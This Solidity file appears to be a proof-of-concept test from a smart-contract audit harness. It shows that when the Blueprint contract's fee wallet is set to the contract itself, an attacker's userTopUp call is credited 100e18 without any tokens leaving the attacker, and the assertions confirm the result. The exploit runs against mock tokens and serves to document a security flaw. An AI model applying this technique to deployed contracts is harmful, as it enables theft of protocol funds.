// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Admin misconfiguration: fee wallet set to Blueprint contract itself
        blueprint.setFeeCollectionWalletAddress(address(blueprint));
        blueprint.addPaymentAddress(address(mockToken));

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 balBefore = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 100e18);

        uint256 balAfter = mockToken.balanceOf(attacker);

        // Harmful outcome: userTopUpMp credited without tokens leaving attacker
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), 100e18);
        assertEq(balAfter, balBefore, "tokens should not have moved");
    }
}
